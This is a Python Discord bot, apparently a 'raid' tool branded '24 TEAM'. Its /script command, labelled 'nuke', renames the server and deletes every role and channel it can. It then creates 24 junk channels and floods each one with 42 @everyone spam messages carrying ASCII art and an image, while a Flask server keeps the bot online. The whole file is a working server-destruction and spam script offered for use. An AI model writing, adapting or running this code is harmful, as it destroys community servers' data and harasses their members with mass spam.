import asyncio
import discord
import os
import io
from discord.ext import commands, tasks
from flask import Flask
from threading import Thread
from waitress import serve

app = Flask(__name__)

@app.route("/")
def home():
    return "Bot está online!"

def run():
    port = int(os.environ.get("PORT", 10000))
    print(f"Iniciando servidor na porta {port}")
    serve(app, host="0.0.0.0", port=port)

def keep_alive():
    t = Thread(target=run, daemon=True)
    t.start()

# CONFIGURAÇÕES DO BOT

QUANTIDADE_CANAIS = 24
QUANTIDADE_MENSAGENS = 42

FRASE = """
# R̶A̶I̶D̶-̶B̶Y̶-̶2̶4̶T̶E̶A̶M̶

@everyone

```
██╗      ██████╗ ██╗   ██╗███████╗
██║     ██╔═══██╗██║   ██║██╔════╝
██║     ██║   ██║██║   ██║█████╗
██║     ██║   ██║╚██╗ ██╔╝██╔══╝
███████╗╚██████╔╝ ╚████╔╝ ███████╗
╚══════╝ ╚═════╝   ╚═══╝  ╚══════╝

████████╗██╗  ██╗███████╗
╚══██╔══╝██║  ██║██╔════╝
   ██║   ███████║█████╗
   ██║   ██╔══██║██╔══╝
   ██║   ██║  ██║███████╗
   ╚═╝   ╚═╝  ╚═╝╚══════╝

██████╗  ██████╗ ██╗    ██╗███████╗██████╗
██╔══██╗██╔═══██╗██║    ██║██╔════╝██╔══██╗
██████╔╝██║   ██║██║ █╗ ██║█████╗  ██████╔╝
██╔═══╝ ██║   ██║██║███╗██║██╔══╝  ██╔══██╗
██║     ╚██████╔╝╚███╔███╔╝███████╗██║  ██║
╚═╝      ╚═════╝  ╚══╝╚══╝ ╚══════╝╚═╝  ╚═╝
```



### we love you crito
"""

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)
@tasks.loop(seconds=10)
async def atualizar_status():
    latencia = bot.latency * 1000

    await bot.change_presence(
        activity=discord.Game(
            name=f"Ping: {latencia:.0f} ms"
        )
    )

# Comando /script



@bot.tree.command(
    name="script",
    description="nuke"
)
async def script(
    interaction: discord.Interaction,
):

    await interaction.guild.edit(name="C̶R̶I̶T̶O̶ W̶A̶S̶ H̶E̶R̶E̶")
    
    await interaction.response.defer(ephemeral=True)

    servidor = interaction.guild
    if servidor is None:
        await interaction.followup.send(
            "Este comando precisa ser executado dentro de um servidor.",
           ephemeral=True
       
        )
        return

    print(f"Servidor: {servidor.name}")
    print(f"ID: {servidor.id}")
    print(f"Bot está no servidor: {bot.get_guild(servidor.id) is not None}")

    # Apagar todos os cargos possíveis
    for cargo in list(servidor.roles):

        if cargo.is_default():
            continue

        if cargo.managed:
            print(f"Cargo protegido: {cargo.name}")
            continue

        try:
            await cargo.delete()
            print(f"Cargo apagado: {cargo.name}")

        except discord.Forbidden:
            print(f"Sem permissão: {cargo.name}")

        except discord.HTTPException as erro:
            print(f"Erro ao apagar {cargo.name}: {erro}")


# Apagar todos os canais
    for canal in list(servidor.channels):
        try:  
           await canal.delete() 
           print(f"Canal excluído: {canal.name}")

        except discord.HTTPException as erro:
           if erro.code == 50074:
            print(f"Canal protegido, ignorado: {canal.name}")
            continue
        except Exception as erro:
           print(f"Erro ao excluir {canal.name}: {erro}")
           continue

    nome_canal = "881416-๓๓รᏋ๓ค๔คห-769ฬ๓๓"

    novos_canais = []

    for i in range(QUANTIDADE_CANAIS):
        canal = await interaction.guild.create_text_channel(nome_canal)
        novos_canais.append(canal)

# Criar lista de tarefas
    tarefas = []

    for canal in novos_canais:
        for i in range(QUANTIDADE_MENSAGENS):
            embed = discord.Embed()
            embed.set_image(url="https://i.pinimg.com/736x/5d/da/93/5dda93774a397a01b03e9a6f5c04205e.jpg")

            tarefas.append(
              canal.send(
              content=f"{FRASE}",
              embed=embed
    )
)
           
    await asyncio.gather(*tarefas)

    try:
        await interaction.followup.send(
            "Canais criados e mensagens enviadas.",
            ephemeral=True
        )

    except Exception as e:
        print(f"Erro ao enviar mensagem: {e}")

# Conectar bot

@bot.event
async def on_ready():
    print(f"Bot conectado como {bot.user}")

    comandos = await bot.tree.sync()
    print(f"{len(comandos)} comandos sincronizados!")

    servidor = bot.get_guild(1574160377619554455)

    if servidor is None:
        print("Servidor não encontrado!")
        return

    if not atualizar_status.is_running():
          atualizar_status.start()

    print("Status atualizado!")
    return

@bot.event
async def on_disconnect():
    print("[AVISO] Bot desconectado do Discord!")

@bot.event
async def on_resumed():
    print("[INFO] Conexão com Discord restaurada!")

@bot.event
async def on_connect():
    print("[INFO] Conectando ao Discord...")

print(r"""
==========================================================

     ____  _  _     _____ _____    _    __  __
    |___ \| || |   |_   _| ____|  / \  |  \/  |
      __) | || |_    | | |  _|   / _ \ | |\/| |
     / __/|__   _|   | | | |___ / ___ \| |  | |
    |_____|  |_|     |_| |_____/_/   \_\_|  |_|

                  [ 24 TEAM ]

          >>> ONE TEAM - ONE FAMILY <<<

==========================================================
""")

TOKEN = os.getenv("DISCORD_TOKEN")

keep_alive()

bot.run(TOKEN)
